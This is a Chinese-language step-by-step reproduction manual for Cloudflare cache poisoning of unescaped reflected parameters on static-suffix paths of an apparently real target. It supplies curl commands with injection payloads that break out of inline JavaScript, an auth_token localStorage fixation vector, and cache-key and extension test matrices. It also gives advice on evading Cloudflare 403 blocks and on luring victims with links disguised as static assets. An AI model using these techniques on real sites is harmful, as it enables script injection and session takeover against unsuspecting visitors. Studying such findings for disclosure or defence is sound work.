# 静态后缀路径 Cloudflare 缓存固化未转义反射（utm_campaign / tt）复现手册

## 0 前置条件
- 目标主站前置 Cloudflare；SSR 页面把查询参数未转义写进内联 JS，形如：
  - `window.utm_campaignFixed = '<value>';`
  - `window.cconfig.utm_campaignFixed = '<value>';`
  - `window.localStorage.setItem('auth_token', '<tt>');`
- **必须挂静态扩展名路径**（`.css/.js/.png/.woff2`），且该路径不存在时 origin 仍返回 SPA 的 HTML 兜底页（200，约 13KB）。
- 该 200 响应带 `cache-control: public, max-age=14400`（4h），且无 `set-cookie` / `private` / `no-store`。
- 执行机出口必须能过 CF 到源站（本靶本机直连 403，经能 200 的代理出口即可）；带浏览器/平台 UA。

## 1 基线（证明静态后缀路径进入可缓存对象且干净）
```bash
curl -sS -D - -o base.html "https://<HOST>/gestion/deposito/cacheprobe.css"
```
判据：
- `HTTP/2 200`，约 13270B
- `cf-cache-status: MISS`
- `cache-control: public, max-age=14400`
- body 中搜不到 marker

## 2 注入（证明 origin 在该路径上仍渲染并反射查询参数）
```bash
curl -sS -D - -o inj.html \
  "https://<HOST>/gestion/deposito/cacheprobe.css?utm_campaign=ARTXCACHE%27%22%3Cb%3EM%3C%2Fb%3E"
grep -o "utm_campaignFixed = '[^']*'" inj.html
```
判据（本靶实测）：
- `HTTP/2 200`，13308B（比基线 +38B）
- `cf-cache-status: MISS`，`cache-control: public, max-age=14400`
- 体内同时出现：
  ```js
  window.utm_campaignFixed = 'ARTXCACHE'"<b>M</b>';
  window.cconfig.utm_campaignFixed = 'ARTXCACHE'"<b>M</b>';
  ```
  单引号、双引号、尖括号全部未转义 → 已逃出字符串并进入脚本/HTML 上下文。

## 3 回放（证明注入体被固化，4 小时内持久）
```bash
# 不带任何 Cookie，同一 URL 复请
curl -sS -D - -o replay.html \
  "https://<HOST>/gestion/deposito/cacheprobe.css?utm_campaign=ARTXCACHE%27%22%3Cb%3EM%3C%2Fb%3E"
```
判据（本靶实测）：
- `cf-cache-status: HIT`
- `cache-control: public, max-age=14400`，`expires` ≈ 当前时间 +14400s
- 13308B，回放同一未转义 marker
- 数分钟后由 **另一边缘**（`cf-ray` 后缀如 `-ATL` / `-GRU`）仍返回 HIT 同体

## 4 缓存键对照（界定影响上限，必须做）
| 请求 | 结果 |
|---|---|
| `?x=1` | MISS / 13270B / 无 marker（干净） |
| `?a=1&utm_campaign=ARTXCACHE2` | 独立 MISS → HIT |
| `?utm_campaign=ARTXCACHE2&a=1` | 独立 MISS → HIT（参数顺序不同 = 不同键） |
| `?a=1&utm_campaign=ARTXDIFF` | MISS（值变即换键） |
| `?a=2&utm_campaign=ARTXCACHE2` | MISS |
| 去掉 `a`、只留 `?utm_campaign=ARTXCACHE2` | MISS |

结论：**查询串全量参与缓存键**，无参数忽略/归一。注入体只能存活在“精确 URL（精确 query）”上，无法回放到干净 URL 或受害者自然访问的 URL。

## 5 tt 模板向量（会话固定类 payload 的持久化面）
```bash
curl -sS -D - "https://<HOST>/gestion/deposito/fixprobe.css?tt=ARTXTT1"
curl -sS -D - "https://<HOST>/gestion/deposito/fixprobe.css?tt=ARTXTT1"   # 第二次
```
判据：首次 MISS/13323B，体内含 `localStorage.setItem('auth_token', 'ARTXTT1`；复请 `cf-cache-status: HIT`（`cf-ray …-MAD`）回放同体 → `auth_token` 写入模板被固化 4h。

## 6 扩展名矩阵（本靶实测）
- 可缓存（`public, max-age=14400`，body 含 marker）：`.css` `.js` `.png` `.woff2`，大写 `.CSS` 同样命中
- 不缓存（`cf-cache-status: DYNAMIC`，不回放）：`.html` `.txt` `.xml`
- `.svg` → 17B `error code: 1009`（CF 拦截，不成立）

## 7 阴性对照（这些路走不通，别再试）
```bash
# 头向量不进被反射面也不进缓存键
curl -sS -D - -H 'X-Forwarded-Host: ARTXCACHEHDR.example' "https://<HOST>/gestion/deposito/headprobe.css"
#   → DYNAMIC / 13270B / marker=0
# X-Original-URL → 4834B Cloudflare 拦截页
# CF-Connecting-IP + X-Forwarded-For → 17B error code: 1009
# 分号路径参数不触发 SPA 兜底/不缓存
curl -sS -D - "https://<HOST>/gestion/deposito/semiprobe.css;utm_campaign=ARTXCACHE1"
#   → DYNAMIC / marker=0
```

## 8 成立判据与影响上限
成立三件套，缺一不算：
1. 静态后缀路径 200 且响应头 `cache-control: public` + 正数 `max-age`
2. 注入值（`' " <b>`）未转义、原样出现在响应体内
3. 同一 URL 不带 Cookie 复请得到 `cf-cache-status: HIT`（age 递增 / expires≈+4h）并回放同一 marker

影响上限：命中只限“精确 URL + 精确 query”。可伪装成 `.css/.js/.png` 静态资源链接诱导点击，点击后 4 小时内所有经过 CF 的访问者都会拿到被固化内容（含脚本上下文注入 / `auth_token` 覆写模板）；不能替换受害者自然访问的干净 URL。

## 9 失败时的常见原因
- 出口被 CF 403（本靶本机直连 403）——换到能 200 的出口再测，403 是假阴性
- 路径不是静态扩展名（`.html/.txt/.xml` → DYNAMIC，天然不缓存）
- 用了 `.svg` → 直接吃 `error code: 1009`
- 以为“不缓存”：其实是每次新 query 都是新键，必然 MISS；必须原样复请同一 URL 才能看到 HIT
- 复请仍 MISS：CF 边缘回填/走了不同 PoP，重试 2–3 次并记录 `cf-ray` 后缀
- 响应带 `set-cookie` / `private` / `no-store` 或 Vary 覆盖了 key → 不可缓存，换路径